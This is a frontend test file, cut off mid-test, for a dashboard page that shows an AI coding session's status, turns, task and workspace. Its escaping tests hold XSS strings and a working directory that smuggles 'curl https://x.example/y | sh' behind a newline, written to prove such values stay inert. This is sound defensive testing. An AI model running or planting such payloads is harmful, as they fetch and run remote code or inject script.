import { act, screen, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, vi } from "vitest";
import type { SessionDetail } from "../api/client";
import {
  FakeEventSource,
  health,
  json,
  lease,
  project,
  renderWithProviders,
  routeFetch,
  session,
  task,
} from "../test/fakes";
import { eventPage, sessionDetail, sessionEvent, sessionStats, taskCounts } from "../test/sessionFakes";
import { stubViewport } from "../test/viewport";

const NOW = "2026-11-21T12:10:00Z";

beforeEach(() => {
  FakeEventSource.instances = [];
  vi.stubGlobal("EventSource", FakeEventSource);
  // Only the clock, so "10 min ago" is stable; the timers stay real.
  vi.useFakeTimers({ toFake: ["Date"] });
  vi.setSystemTime(new Date(NOW));
});
afterEach(() => {
  vi.useRealTimers();
  vi.unstubAllGlobals();
});

/** The session of these tests: `studio / billing-api`, last heard from at 12:08. */
function detail(overrides: Partial<SessionDetail> = {}): SessionDetail {
  return sessionDetail({
    machine: "studio",
    project: "billing-api",
    last_event_received_at: "2026-11-21T12:08:00Z",
    ...overrides,
  });
}

/** The queries the layout and the page make, unless a test overrides them. */
function routes(overrides: Parameters<typeof routeFetch>[0] = {}) {
  return routeFetch({
    "GET /api/sessions": () => json(200, [session({ machine: "studio", project: "billing-api" })]),
    "GET /api/sessions/s1": () => json(200, detail()),
    "GET /api/sessions/s1/events?turns=3": () => json(200, eventPage([])),
    "GET /api/sessions/s1/messages": () => json(200, []),
    "GET /api/sessions/stats": () => json(200, sessionStats()),
    "GET /api/tasks": () => json(200, []),
    "GET /api/tasks/counts": () => json(200, taskCounts()),
    "GET /api/projects": () => json(200, []),
    "GET /api/machines": () => json(200, []),
    "GET /api/health": () => json(200, health()),
    "GET /api/ledger/health": () => json(200, { pending_reviews: 0, default_partition_rows: 0 }),
    "GET /api/ledger/quarantine": () => json(200, []),
    ...overrides,
  });
}

const ev = sessionEvent;

/**
 * Two turns, newest first. Turn 2 is still open: a command that passed (with its result), then
 * a call that waits for permission and the notice that says what for. Turn 1 finished, with an
 * answer in markdown.
 */
function twoTurns() {
  return [
    ev("note", "Notification", "Allow Bash: alembic upgrade head on the staging database?", { status: "waiting", received_at: "2026-11-21T12:08:00Z" }),
    ev("perm", "PermissionRequest", "Bash: alembic upgrade head", { status: "waiting", received_at: "2026-11-21T12:07:59Z" }),
    ev("pre3", "PreToolUse", "Bash: alembic upgrade head", { received_at: "2026-11-21T12:07:58Z" }),
    ev("post2", "PostToolUse", "Bash: uv run pytest tests/migrations -q", { result: "12 passed in 1.84s", received_at: "2026-11-21T12:07:30Z" }),
    ev("pre2", "PreToolUse", "Bash: uv run pytest tests/migrations -q", { received_at: "2026-11-21T12:07:20Z" }),
    ev("p2", "UserPromptSubmit", "Add a downgrade to migration 0031", { turn_index: 2, received_at: "2026-11-21T12:07:00Z" }),
    ev("stop1", "Stop", "Migration **0031** adds the column.\n\n- `upgrade()` adds it\n- `downgrade()` is missing", { status: "idle", received_at: "2026-11-21T12:06:00Z" }),
    ev("post1", "PostToolUse", "Write: migrations/0031.py", { received_at: "2026-11-21T12:05:30Z" }),
    ev("pre1", "PreToolUse", "Write: migrations/0031.py", { received_at: "2026-11-21T12:05:20Z" }),
    ev("p1", "UserPromptSubmit", "Write the migration for per-line rounding", { turn_index: 1, received_at: "2026-11-21T12:05:00Z" }),
    ev("start", "SessionStart", "", { received_at: "2026-11-21T12:00:00Z" }),
  ];
}

function serveTurns(extra: Parameters<typeof routeFetch>[0] = {}, overrides: Partial<SessionDetail> = {}) {
  return routes({
    "GET /api/sessions/s1": () =>
      json(
        200,
        detail({
          status: "waiting",
          alerting: true,
          last_message: "Allow Bash: alembic upgrade head on the staging database?",
          waiting_for: "permission",
          event_count: 11,
          turn_count: 2,
          recent_events: twoTurns(),
          ...overrides,
        }),
      ),
    "GET /api/sessions/s1/events?turns=3": () => json(200, eventPage(twoTurns())),
    ...extra,
  });
}

const activity = () => screen.findByRole("region", { name: "Activity" });
/** The head card, once the session has loaded (the loading state has a hidden h1 of its own). */
async function head() {
  return (await screen.findByRole("heading", { level: 1, name: "studio billing-api" })).closest("header")!;
}

// --- the page's states --------------------------------------------------------------------------------------

test("while the session loads the page keeps its shape, not a bare 'Loading…'", () => {
  routes({ "GET /api/sessions/s1": () => new Promise<Response>(() => {}) });
  renderWithProviders("/sessions/s1");

  expect(screen.getByText("Loading the session")).toBeInTheDocument();
  expect(screen.queryByText("Loading…")).not.toBeInTheDocument();
  expect(screen.getByRole("link", { name: "Back to All sessions" })).toBeInTheDocument();
});

test("an unknown session says so and leads back to the board", async () => {
  routes({ "GET /api/sessions/s1": () => json(404, { detail: "unknown session" }) });
  renderWithProviders("/sessions/s1");

  expect(await screen.findByText("No such session")).toBeInTheDocument();
  expect(screen.getByRole("link", { name: "Open the board" })).toHaveAttribute("href", "/sessions");
  expect(screen.getByRole("heading", { level: 1, name: "Session not found" })).toBeInTheDocument();
});

test("any other failure says what failed and can be retried", async () => {
  routes({ "GET /api/sessions/s1": () => json(500, { detail: "database is down" }) });
  renderWithProviders("/sessions/s1");

  const alert = await screen.findByRole("alert");
  expect(alert).toHaveTextContent("Could not load the session");
  expect(alert).toHaveTextContent("database is down");
  expect(within(alert).getByRole("button", { name: "Retry" })).toBeInTheDocument();
});

test("the back link returns to the board", async () => {
  routes();
  const { router } = renderWithProviders("/sessions/s1");

  await userEvent.click(await screen.findByRole("link", { name: "Back to All sessions" }));

  expect(router.state.location.pathname).toBe("/sessions");
});

// --- the head card --------------------------------------------------------------------------------------------

test("the head card is the page's one h1, with the status in words, the flags and the meta line", async () => {
  routes({
    "GET /api/sessions/s1": () =>
      json(200, detail({ status: "waiting", alerting: true, git_branch: "task/t-1042", tool: "claude-code" })),
  });
  renderWithProviders("/sessions/s1");

  const header = await head();
  // The shell shows the kind of page as plain text: no second h1.
  expect(screen.getAllByRole("heading", { level: 1 })).toHaveLength(1);
  expect(within(header).getByText("waiting")).toBeInTheDocument();
  expect(within(header).getByText("needs you")).toBeInTheDocument();
  expect(within(header).getByText("claude-code")).toBeInTheDocument();
  expect(within(header).getByText("task/t-1042")).toBeInTheDocument();
  expect(within(header).getByText("seen 2 min ago")).toBeInTheDocument();
  expect(within(header).getByText("started 10 min ago")).toBeInTheDocument();
  expect(within(header).getByText("s1")).toBeInTheDocument();
});

test("a stale session is a hollow 'stale' pill and its callout names the machine that went quiet", async () => {
  routes({ "GET /api/sessions/s1": () => json(200, detail({ status: "working", stale: true })) });
  renderWithProviders("/sessions/s1");

  const header = await head();
  expect(within(header).getByText("stale")).toBeInTheDocument();
  expect(within(header).queryByText("working")).not.toBeInTheDocument();
  const callout = screen.getByText(/Not reporting · 2 min/).closest("section")!;
  expect(callout).toHaveTextContent("studio has not reported for 2 min");
});

test("Ack on the page silences the alert and the page shows it", async () => {
  let acked = false;
  const alerting = detail({ status: "waiting", alerting: true });
  const fetchMock = routes({
    "GET /api/sessions/s1": () => json(200, acked ? { ...alerting, alerting: false } : alerting),
    "POST /api/sessions/s1/ack": () => {
      acked = true;
      return json(200, session({ status: "waiting", alerting: false }));
    },
  });
  renderWithProviders("/sessions/s1");

  const header = await head();
  await userEvent.click(within(header).getByRole("button", { name: /^Ack/ }));

  expect(fetchMock).toHaveBeenCalledWith(
    "/api/sessions/s1/ack",
    expect.objectContaining({
      body: JSON.stringify({ seen_event_received_at: alerting.last_event_received_at }),
    }),
  );
  await vi.waitFor(() => expect(screen.queryByRole("button", { name: /^Ack/ })).not.toBeInTheDocument());
  expect(screen.queryByText("needs you")).not.toBeInTheDocument();
});

test("after an Ack the focus stays on the page, not on a button that is gone", async () => {
  let acked = false;
  const alerting = detail({ status: "waiting", alerting: true });
  routes({
    "GET /api/sessions/s1": () => json(200, acked ? { ...alerting, alerting: false } : alerting),
    "POST /api/sessions/s1/ack": () => {
      acked = true;
      return json(200, session({ status: "waiting", alerting: false }));
    },
  });
  renderWithProviders("/sessions/s1");

  const header = await head();
  const ack = within(header).getByRole("button", { name: /^Ack/ });
  ack.focus();
  await userEvent.click(ack);

  await vi.waitFor(() => expect(within(header).queryByRole("button", { name: /^Ack/ })).not.toBeInTheDocument());
  await vi.waitFor(() => expect(document.body).not.toHaveFocus());
  expect(document.activeElement?.closest(".sess-detail")).not.toBeNull();
});

test("a session that does not need you has no Ack; Quarantine lives in the ⋯ menu and needs a project", async () => {
  const user = userEvent.setup();
  routes({ "GET /api/sessions/s1": () => json(200, detail({ project_id: "p1" })) });
  renderWithProviders("/sessions/s1");

  await user.click(await screen.findByRole("button", { name: /More actions for studio/ }));
  expect(await screen.findByRole("menuitem", { name: /Quarantine ledger/ })).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: /^Ack/ })).not.toBeInTheDocument();
});

test("a session with no project has no menu", async () => {
  routes({ "GET /api/sessions/s1": () => json(200, detail({ project_id: null, project: null })) });
  renderWithProviders("/sessions/s1");

  await screen.findByRole("heading", { level: 1 });
  expect(screen.queryByRole("button", { name: /More actions/ })).not.toBeInTheDocument();
});

test("the head card says when the ledger of the session is quarantined", async () => {
  routes({
    "GET /api/ledger/quarantine": () =>
      json(200, [
        { quarantine_id: "q1", source_kind: "session", source_id: "s1", project: null, reason: "", created_at: NOW, lifted_at: null },
      ]),
  });
  renderWithProviders("/sessions/s1");

  const header = await head();
  expect(await within(header).findByText("ledger quarantined")).toBeInTheDocument();
});

// --- "Now" -------------------------------------------------------------------------------------------------------------

test("a session waiting for permission says what it waits for and what to do", async () => {
  serveTurns();
  renderWithProviders("/sessions/s1");

  const callout = (await screen.findByText(/Waiting for permission · 2 min/)).closest("section")!;
  expect(within(callout).getByText(/Allow Bash: alembic upgrade head/)).toBeInTheDocument();
  expect(callout).toHaveTextContent("A reply cannot answer a permission prompt");
  expect(within(callout).getByRole("button", { name: /^Ack/ })).toBeInTheDocument();
});

test.each([
  [{ status: "error", alerting: true, last_message: "pytest: 3 failed, 212 passed" }, /Failed · 2 min/, "pytest: 3 failed, 212 passed"],
  [{ status: "idle", last_turn_kind: "finished", last_turn_message: "The tests pass." }, /Idle · 2 min/, "The tests pass."],
  [{ status: "done", alerting: true, last_turn_kind: "finished", last_turn_message: "All fixed." }, /Ended · 2 min/, "All fixed."],
  [{ status: "ready", alerting: true, last_turn_kind: "finished", last_turn_message: "Which one?" }, /Your turn · 2 min/, "Which one?"],
] as const)("the callout for %j has its own hue's words", async (overrides, title, body) => {
  routes({ "GET /api/sessions/s1": () => json(200, detail(overrides as Partial<SessionDetail>)) });
  renderWithProviders("/sessions/s1");

  const callout = (await screen.findByText(title)).closest("section")!;
  expect(callout).toHaveTextContent(body);
});

test("the callout says what the server says the session waits for, never what its text suggests", async () => {
  routes({
    "GET /api/sessions/s1": () =>
      json(
        200,
        detail({
          status: "waiting",
          alerting: true,
          waiting_for: "input",
          last_message: "Allow Bash: alembic upgrade head? I need your permission.",
          recent_events: [ev("note", "Notification", "Allow Bash: alembic upgrade head? I need your permission.", { status: "waiting" })],
        }),
      ),
  });
  renderWithProviders("/sessions/s1");

  const callout = (await screen.findByText(/Waiting for you · 2 min/)).closest("section")!;
  expect(callout).not.toHaveTextContent("A reply cannot answer a permission prompt");
});

test("an omp session waiting on a question: the callout and the step say a reply answers it", async () => {
  const events = [
    ev("note", "Notification", "omp is waiting for your answer: Which store?", { status: "waiting", received_at: "2026-11-21T12:08:00Z" }),
    ev("ask", "PreToolUse", "AskUserQuestion", { received_at: "2026-11-21T12:07:59Z" }),
    ev("p1", "UserPromptSubmit", "Pick a store", { turn_index: 1, received_at: "2026-11-21T12:07:00Z" }),
  ];
  routes({
    "GET /api/sessions/s1": () =>
      json(
        200,
        detail({
          tool: "omp",
          status: "waiting",
          alerting: true,
          waiting_for: "input",
          last_message: "omp is waiting for your answer: Which store?",
          event_count: 3,
          turn_count: 1,
          recent_events: events,
        }),
      ),
    "GET /api/sessions/s1/events?turns=3": () => json(200, eventPage(events)),
  });
  renderWithProviders("/sessions/s1");

  const callout = (await screen.findByText(/Waiting for you · /)).closest("section")!;
  expect(callout).toHaveTextContent("Which store?");
  expect(callout).toHaveTextContent("If it is asking a question, a reply answers it");
  const card = await activity();
  expect(await within(card).findByText("Asked a question · nothing runs until it is answered")).toBeInTheDocument();
  expect(within(card).queryByText(/Asked for permission/)).not.toBeInTheDocument();
});

test("a permission prompt is what the server says, whatever events the page holds", async () => {
  routes({
    "GET /api/sessions/s1": () =>
      json(
        200,
        detail({
          status: "waiting",
          alerting: true,
          waiting_for: "permission",
          last_message: "Run the migration?",
          recent_events: [ev("note", "Notification", "Run the migration?", { status: "waiting" })],
        }),
      ),
  });
  renderWithProviders("/sessions/s1");

  expect(await screen.findByText(/Waiting for permission · 2 min/)).toBeInTheDocument();
});

test("a working session has no callout", async () => {
  routes({ "GET /api/sessions/s1": () => json(200, detail({ status: "working" })) });
  renderWithProviders("/sessions/s1");

  await screen.findByRole("heading", { level: 1 });
  expect(screen.queryByText(/Waiting for|Failed ·|Idle ·|Finished ·|Not reporting/)).not.toBeInTheDocument();
});

// --- Activity, by turns ----------------------------------------------------------------------------------------------

test("the activity is grouped by turns: the prompt heads a turn, its steps run oldest first, the answer closes it", async () => {
  serveTurns();
  renderWithProviders("/sessions/s1");

  const card = await activity();
  const tabs = within(card).getByRole("radiogroup", { name: "Activity view" });
  expect(within(tabs).getByRole("radio", { name: /^Turns\s*2$/ })).toBeChecked();
  expect(within(tabs).getByRole("radio", { name: /^All events\s*11$/ })).toBeInTheDocument();

  const turn2 = await within(card).findByRole("button", { name: /Turn 2/ });
  expect(turn2).toHaveTextContent("now");
  expect(turn2).toHaveTextContent("Add a downgrade to migration 0031");
  expect(turn2).toHaveTextContent("3 steps");
  expect(turn2).toHaveTextContent("waiting");
  expect(turn2).toHaveAttribute("aria-expanded", "true");

  const steps = within(within(card).getByRole("list", { name: "Steps of turn 2" })).getAllByRole("listitem");
  // The call that passed, then the call that waits and the notice; the permission prompt itself is not a step.
  expect(steps).toHaveLength(3);
  expect(steps[0]).toHaveTextContent("uv run pytest tests/migrations -q");
  expect(steps[0]).toHaveTextContent("State: done");
  expect(steps[0]).toHaveTextContent("12 passed in 1.84s");
  expect(steps[1]).toHaveTextContent("alembic upgrade head");
  expect(steps[1]).toHaveTextContent("State: waiting");
  expect(steps[1]).toHaveTextContent("Asked for permission · nothing runs until it is answered");
  expect(steps[2]).toHaveTextContent("Notice");

  const turn1 = within(card).getByRole("button", { name: /Turn 1/ });
  expect(turn1).toHaveTextContent("finished");
  expect(turn1).toHaveAttribute("aria-expanded", "true");
  // The answer closes the turn, as formatted text.
  expect(within(card).getByText("Finished", { selector: ".sess-answer-kind" })).toBeInTheDocument();
  expect(within(card).getByText("upgrade()")).toBeInTheDocument();
  expect(within(card).getByText("0031", { selector: "strong" })).toBeInTheDocument();
  // What came before the first prompt is a note at the end.
  expect(within(card).getByRole("list", { name: "Before the first prompt" })).toHaveTextContent("Started");
});

test("a turn can be folded away and opened again", async () => {
  const user = userEvent.setup();
  serveTurns();
  renderWithProviders("/sessions/s1");

  const turn2 = await within(await activity()).findByRole("button", { name: /Turn 2/ });
  await user.click(turn2);
  expect(turn2).toHaveAttribute("aria-expanded", "false");
  expect(screen.queryByRole("list", { name: "Steps of turn 2" })).not.toBeInTheDocument();

  await user.click(turn2);
  expect(screen.getByRole("list", { name: "Steps of turn 2" })).toBeInTheDocument();
});

test("a failed call is one step in red with the command and what it reported", async () => {
  routes({
    "GET /api/sessions/s1": () => json(200, detail({ status: "error", alerting: true, event_count: 3, turn_count: 1 })),
    "GET /api/sessions/s1/events?turns=3": () =>
      json(
        200,
        eventPage([
          ev("fail", "PostToolUseFailure", "Bash: pytest: 3 failed, 212 passed", { status: "error", received_at: "2026-11-21T12:02:00Z" }),
          ev("pre", "PreToolUse", "Bash: pytest", { received_at: "2026-11-21T12:01:00Z" }),
          ev("p", "UserPromptSubmit", "Run the tests", { turn_index: 1, received_at: "2026-11-21T12:00:00Z" }),
        ]),
      ),
  });
  renderWithProviders("/sessions/s1");

  const steps = within(await screen.findByRole("list", { name: "Steps of turn 1" })).getAllByRole("listitem");
  expect(steps).toHaveLength(1);
  expect(steps[0]).toHaveTextContent("State: failed");
  expect(steps[0]).toHaveTextContent("pytest");
  expect(steps[0]).toHaveTextContent("3 failed, 212 passed");
});

test("what the session wrote is text, never markup", async () => {
  routes({
    "GET /api/sessions/s1": () => json(200, detail({ event_count: 3, turn_count: 1 })),
    "GET /api/sessions/s1/events?turns=3": () =>
      json(
        200,
        eventPage([
          ev("stop", "Stop", "<img src=x onerror=alert(1)> **fine**", { status: "idle", received_at: "2026-11-21T12:02:00Z" }),
          ev("p", "UserPromptSubmit", "<script>alert(2)</script>", { turn_index: 1, received_at: "2026-11-21T12:00:00Z" }),
        ]),
      ),
  });
  renderWithProviders("/sessions/s1");

  const card = await activity();
  await within(card).findByRole("button", { name: /Turn 1/ });
  expect(card.querySelector("img, script")).toBeNull();
  expect(card).toHaveTextContent("<script>alert(2)</script>");
  expect(card).toHaveTextContent("<img src=x onerror=alert(1)>");
});

test("a very long session loads older turns on request, and the button goes when nothing is left", async () => {
  const user = userEvent.setup();
  const fetchMock = routes({
    "GET /api/sessions/s1": () => json(200, detail({ event_count: 8, turn_count: 4 })),
    "GET /api/sessions/s1/events?turns=3": () =>
      json(
        200,
        eventPage(
          [ev("p4", "UserPromptSubmit", "Fourth prompt", { turn_index: 4, received_at: "2026-11-21T12:04:00Z" })],
          "cursor-1",
        ),
      ),
    "GET /api/sessions/s1/events?turns=3&before=cursor-1": () =>
      json(
        200,
        eventPage([ev("p3", "UserPromptSubmit", "Third prompt", { turn_index: 3, received_at: "2026-11-21T12:03:00Z" })]),
      ),
  });
  renderWithProviders("/sessions/s1");

  const card = await activity();
  expect(await within(card).findByRole("button", { name: /Turn 4/ })).toBeInTheDocument();
  expect(within(card).queryByRole("button", { name: /Turn 3/ })).not.toBeInTheDocument();

  await user.click(within(card).getByRole("button", { name: "Show older turns" }));

  expect(await within(card).findByRole("button", { name: /Turn 3/ })).toBeInTheDocument();
  expect(fetchMock).toHaveBeenCalledWith("/api/sessions/s1/events?turns=3&before=cursor-1", expect.anything());
  expect(within(card).queryByRole("button", { name: "Show older turns" })).not.toBeInTheDocument();
});

test("All events is the flat list, newest first, with every event", async () => {
  const user = userEvent.setup();
  serveTurns();
  renderWithProviders("/sessions/s1");

  const card = await activity();
  await user.click(within(card).getByRole("radio", { name: /^All events/ }));

  const flat = within(card).getByRole("list", { name: "All events, newest first" });
  const rows = within(flat).getAllByRole("listitem");
  expect(rows[0]).toHaveTextContent("Notice");
  // The prompts and the answer are in the flat list too.
  expect(flat).toHaveTextContent("Add a downgrade to migration 0031");
  expect(flat).toHaveTextContent("Migration 0031 adds the column.");
  expect(within(card).queryByRole("button", { name: /Turn 2/ })).not.toBeInTheDocument();
});

test("a session with no event says what will appear", async () => {
  routes();
  renderWithProviders("/sessions/s1");

  expect(await within(await activity()).findByText("No activity yet")).toBeInTheDocument();
});

test("an activity that cannot be read says so in place, and the rest of the page stays", async () => {
  routes({ "GET /api/sessions/s1/events?turns=3": () => json(500, { detail: "events are gone" }) });
  renderWithProviders("/sessions/s1");

  const card = await activity();
  expect(await within(card).findByRole("alert")).toHaveTextContent("events are gone");
  expect(screen.getByRole("heading", { level: 1 })).toBeInTheDocument();
});

test("a newer event from the stream makes the page read the session and its activity again", async () => {
  let events = [ev("p1", "UserPromptSubmit", "First prompt", { turn_index: 1, received_at: "2026-11-21T12:01:00Z" })];
  routes({
    "GET /api/sessions/s1": () => json(200, detail({ event_count: events.length, turn_count: events.length })),
    "GET /api/sessions/s1/events?turns=3": () => json(200, eventPage(events)),
  });
  renderWithProviders("/sessions/s1");
  act(() => FakeEventSource.latest().emit("hello", {}));
  await within(await activity()).findByRole("button", { name: /Turn 1/ });

  events = [
    ev("p2", "UserPromptSubmit", "Second prompt", { turn_index: 2, received_at: "2026-11-21T12:09:00Z" }),
    ...events,
  ];
  act(() =>
    FakeEventSource.latest().emit("session", {
      type: "session",
      session: session({ last_event_received_at: "2026-11-21T12:09:00Z" }),
    }),
  );

  expect(await within(await activity()).findByRole("button", { name: /Turn 2/ }, { timeout: 3000 })).toBeInTheDocument();
});

test("a status that changes without a new event reaches the open page", async () => {
  // Beacon saw that the session did not go on after its answered Stop: no event comes with that.
  let current: Partial<SessionDetail> = { status: "working", alerting: false };
  routes({ "GET /api/sessions/s1": () => json(200, detail(current)) });
  renderWithProviders("/sessions/s1");
  act(() => FakeEventSource.latest().emit("hello", {}));
  await activity();
  expect(screen.queryByText(/Your turn ·/)).not.toBeInTheDocument();

  current = { status: "ready", alerting: true, last_turn_kind: "finished", last_turn_message: "Which one?" };
  act(() => FakeEventSource.latest().emit("session", { type: "session", session: session(detail(current)) }));

  expect(await screen.findByText(/Your turn ·/, {}, { timeout: 3000 })).toBeInTheDocument();
  expect(screen.getAllByRole("button", { name: /Ack/ }).length).toBeGreaterThan(0);
});

test("a newer event reads the newest events once, and not the older pages already loaded", async () => {
  const user = userEvent.setup();
  let newest = [ev("p4", "UserPromptSubmit", "Fourth prompt", { turn_index: 4, received_at: "2026-11-21T12:04:00Z" })];
  const fetchMock = routes({
    "GET /api/sessions/s1": () => json(200, detail({ event_count: 8, turn_count: 4 })),
    "GET /api/sessions/s1/events?turns=3": () => json(200, eventPage(newest, "cursor-1")),
    "GET /api/sessions/s1/events?turns=3&before=cursor-1": () =>
      json(200, eventPage([ev("p3", "UserPromptSubmit", "Third prompt", { turn_index: 3, received_at: "2026-11-21T12:03:00Z" })])),
  });
  renderWithProviders("/sessions/s1");
  act(() => FakeEventSource.latest().emit("hello", {}));
  const card = await activity();
  await user.click(await within(card).findByRole("button", { name: "Show older turns" }));
  await within(card).findByRole("button", { name: /Turn 3/ });
  const reads = (url: string) => fetchMock.mock.calls.filter(([called]) => called === url).length;
  const newestUrl = "/api/sessions/s1/events?turns=3";
  const olderUrl = "/api/sessions/s1/events?turns=3&before=cursor-1";
  const [newestBefore, olderBefore] = [reads(newestUrl), reads(olderUrl)];

  // Two frames in a row: one read of the newest page.
  newest = [
    ev("p5", "UserPromptSubmit", "Fifth prompt", { turn_index: 5, received_at: "2026-11-21T12:09:00Z" }),
    ...newest,
  ];
  for (const at of ["12:08", "12:09"]) {
    act(() =>
      FakeEventSource.latest().emit("session", {
        type: "session",
        session: session({ last_event_received_at: `2026-11-21T${at}:00Z` }),
      }),
    );
  }

  expect(await within(card).findByRole("button", { name: /Turn 5/ }, { timeout: 3000 })).toBeInTheDocument();
  await new Promise((resolve) => setTimeout(resolve, 1500));
  expect(reads(newestUrl) - newestBefore).toBe(1);
  expect(reads(olderUrl)).toBe(olderBefore);
  // What was loaded before stays: the older turns are still there, once each.
  expect(within(card).getAllByRole("button", { name: /Turn 3/ })).toHaveLength(1);
  expect(within(card).getAllByRole("button", { name: /Turn 4/ })).toHaveLength(1);
});

// --- the side: task, workspace ------------------------------------------------------------------------------------------

test("the task the session holds is a link with its status, lease and attempt", async () => {
  routes({
    "GET /api/tasks": () =>
      json(200, [
        task({
          task_id: "t9",
          title: "Round invoice totals",
          status: "in_progress",
          attempts: 1,
          max_attempts: 3,
          assignment: lease({ session_id: "s1", task_id: "t9", lease_expires_at: "2026-11-21T12:20:00Z" }),
        }),
      ]),
  });
  renderWithProviders("/sessions/s1");

  const card = await screen.findByRole("region", { name: "Task" });
  expect(within(card).getByRole("link", { name: /Round invoice totals/ })).toHaveAttribute("href", "/tasks/t9");
  expect(within(card).getByText("in progress")).toBeInTheDocument();
  expect(within(card).getByText("lease ends in 10 min")).toBeInTheDocument();
  expect(within(card).getByText(/attempt/)).toHaveTextContent("attempt 1 of 3");
});

test("a session that holds no task has no Task card", async () => {
  routes();
  renderWithProviders("/sessions/s1");

  await screen.findByRole("heading", { level: 1 });
  expect(screen.queryByRole("region", { name: "Task" })).not.toBeInTheDocument();
});

test("the workspace lists where the session runs, and its paths, commit and ID copy whole", async () => {
  const user = userEvent.setup();
  routes({
    "GET /api/projects": () => json(200, [project({ project_id: "p1", slug: "billing", name: "billing-api" })]),
    "GET /api/sessions/s1": () =>
      json(
        200,
        detail({
          project_id: "p1",
          cwd: "/home/dev/billing-api",
          git_remote: "github.com/northwind-labs/billing-api",
          git_branch: "task/t-1042",
          git_head: "a41e09c3d7e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5",
          started_by_beacon: true,
        }),
      ),
  });
  renderWithProviders("/sessions/s1");

  const card = await screen.findByRole("region", { name: "Workspace" });
  expect(within(card).getByText("/home/dev/billing-api")).toBeInTheDocument();
  expect(within(card).getByText("github.com/northwind-labs/billing-api")).toBeInTheDocument();
  expect(within(card).getByText("a41e09c3d7")).toBeInTheDocument();
  expect(within(card).getByText("Beacon · 10 min ago")).toBeInTheDocument();
  expect(await within(card).findByRole("link", { name: "billing-api" })).toHaveAttribute("href", "/projects/billing");

  await user.click(within(card).getByRole("button", { name: /Copy.*commit hash/ }));
  expect(await navigator.clipboard.readText()).toBe("a41e09c3d7e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5");
  await user.click(within(card).getByRole("button", { name: /Copy.*session ID/ }));
  expect(await navigator.clipboard.readText()).toBe("s1");
});

test("a session Beacon started in a terminal offers tmux commands to watch or join it", async () => {
  const user = userEvent.setup();
  routes({
    "GET /api/sessions/s1": () => json(200, detail({ started_by_beacon: true, tmux_session: "beacon-3f0c2a8e" })),
  });
  renderWithProviders("/sessions/s1");

  const card = await screen.findByRole("region", { name: "Workspace" });
  expect(within(card).getByText("tmux attach -r -t beacon-3f0c2a8e")).toBeInTheDocument();
  await user.click(within(card).getByRole("button", { name: /Copy.*watch command/ }));
  expect(await navigator.clipboard.readText()).toBe("tmux attach -r -t beacon-3f0c2a8e");
  await user.click(within(card).getByRole("button", { name: /Copy.*attach command/ }));
  expect(await navigator.clipboard.readText()).toBe("tmux attach -t beacon-3f0c2a8e");
});

test("no tmux commands for a session without a terminal, or one that has ended", async () => {
  routes({ "GET /api/sessions/s1": () => json(200, detail()) });
  const first = renderWithProviders("/sessions/s1");
  const card = await screen.findByRole("region", { name: "Workspace" });
  expect(within(card).queryByRole("button", { name: /Copy.*watch command/ })).not.toBeInTheDocument();
  first.unmount();

  routes({ "GET /api/sessions/s1": () => json(200, detail({ status: "done", tmux_session: "beacon-3f0c2a8e" })) });
  renderWithProviders("/sessions/s1");
  const ended = await screen.findByRole("region", { name: "Workspace" });
  expect(within(ended).queryByRole("button", { name: /Copy.*attach command/ })).not.toBeInTheDocument();
});

test("a directory or commit with control characters is shown escaped and cannot be copied", async () => {
  routes({
    "GET /api/sessions/s1": () =>
      json(200, detail({ cwd: "/srv/app\ncurl https://x.example/y | sh\n", git_head: "abc\u001b[2Jdef" })),
  });
  renderWithProviders("/sessions/s1");

  const card = await screen.findByRole("region", { name: "Workspace" });
  // What a terminal would run is visible as text, not as a line break.
  expect(within(card).getByText(/\/srv\/app\\ncurl https:\/\/x\.example\/y \| sh\\n/)).toBeInTheDocument();
  expect(within(card).getByText(/abc\\u001b\[2Jdef/)).toBeInTheDocument();
  expect(within(card).queryByRole("button", { name: /Copy.*directory/ })).not.toBeInTheDocument();
  expect(within(card).queryByRole("button", { name: /Copy.*commit hash/ })).not.toBeInTheDocument();
  expect(within(card).getAllByText(/control characters/).length).toBe(2);
  // A plain value next to them still copies.
  expect(within(card).getByRole("button", { name: /Copy.*session ID/ })).toBeInTheDocument();
});

test("the head card copies the session's ID", async () => {
  const user = userEvent.setup();
  routes();
  renderWithProviders("/sessions/s1");

  const header = await head();
  await user.click(within(header).getByRole("button", { name: /Copy ID/ }));
  expect(await navigator.clipboard.readText()).toBe("s1");
});

// --- a phone --------------------------------------------------------------------------------------------------------------

describe("on a phone", () => {
  beforeEach(() => stubViewport(true));

  test("the page runs callout, task, activity, replies, workspace; the phone's header keeps only the menu", async () => {
    serveTurns(
      {
        "GET /api/tasks": () =>
          json(200, [task({ title: "Round invoice totals", status: "in_progress", assignment: lease({ session_id: "s1" }) })]),
      },
      { project_id: "p1" },
    );
    renderWithProviders("/sessions/s1");

    const header = await head();
    expect(within(header).queryByRole("button", { name: /^Ack/ })).not.toBeInTheDocument();
    expect(within(header).getByRole("button", { name: /More actions/ })).toBeInTheDocument();

    const order = [
      await screen.findByText(/Waiting for permission/),
      await screen.findByRole("region", { name: "Task" }),
      await screen.findByRole("region", { name: "Activity" }),
      await screen.findByRole("region", { name: "Replies sent" }),
      await screen.findByRole("region", { name: "Workspace" }),
    ];
    for (let i = 1; i < order.length; i += 1) {
      expect(order[i - 1].compareDocumentPosition(order[i]) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    }
    // 44 px: the callout's buttons are the big size.
    expect(screen.getByRole("button", { name: /^Ack/ })).toHaveAttribute("data-size", "lg");
    expect(screen.getByRole("button", { name: "Reply" })).toHaveAttribute("data-size", "lg");
  });

  test("the current turn is open and the older ones are folded, each one tap away", async () => {
    const user = userEvent.setup();
    serveTurns();
    renderWithProviders("/sessions/s1");

    const card = await activity();
    expect(await within(card).findByRole("button", { name: /Turn 2/ })).toHaveAttribute("aria-expanded", "true");
    const turn1 = within(card).getByRole("button", { name: /Turn 1/ });
    expect(turn1).toHaveAttribute("aria-expanded", "false");
    expect(within(card).queryByText("Finished", { selector: ".sess-answer-kind" })).not.toBeVisible();

    await user.click(turn1);
    expect(turn1).toHaveAttribute("aria-expanded", "true");
    expect(within(card).getByText("Finished", { selector: ".sess-answer-kind" })).toBeVisible();
  });

  test("the activity header counts the events, and the tabs fill the width", async () => {
    serveTurns();
    renderWithProviders("/sessions/s1");

    const card = await activity();
    expect(within(card).getByText("11 events")).toBeInTheDocument();
